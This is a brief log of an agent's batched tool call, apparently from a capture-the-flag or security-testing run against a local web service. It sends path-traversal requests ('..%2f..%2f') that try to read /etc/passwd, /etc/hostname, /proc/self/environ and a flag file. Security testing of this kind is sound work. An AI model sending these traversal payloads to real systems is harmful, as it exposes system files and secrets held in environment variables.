# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"u2_passwd","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2f..%2fetc%2fpasswd"},"reason":"2层上跳读 /etc/passwd 验证是否到达根","tool_name":"do_http_request"},{"identifier":"u2_hostname","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2f..%2fetc%2fhostname"},"reason":"2层上跳读 /etc/hostname","tool_name":"do_http_request"},{"identifier":"u2_procenv","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2f..%2fproc%2fself%2fenviron"},"reason":"2层上跳读进程环境变量","tool_name":"do_http_request"},{"identifier":"u2_flaglower","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2f..%2fflag"},"reason":"2层上跳 /flag","tool_name":"do_http_request"}],"identifier":"root_file_probe"}
```

